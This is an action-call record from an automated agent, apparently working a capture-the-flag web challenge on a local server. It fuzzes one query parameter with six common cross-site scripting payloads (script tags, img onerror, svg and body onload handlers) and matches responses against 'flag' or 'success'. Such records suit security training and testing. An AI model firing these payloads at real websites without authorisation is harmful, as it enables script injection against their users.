# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":6,"query":{"name":"{{params(payload)}}"},"regexp-match":"(?i)(success|flag|congrat|win|alert)","url":"http://127.0.0.1:32816/page","variables":{"payload":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003cscript\u003ealert('XSS')\u003c/script\u003e","alert('XSS')","\u003csvg onload=alert('XSS')\u003e","\u003cimg src=x onerror=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e"]}},"identifier":"xss_success_keywords"}
```

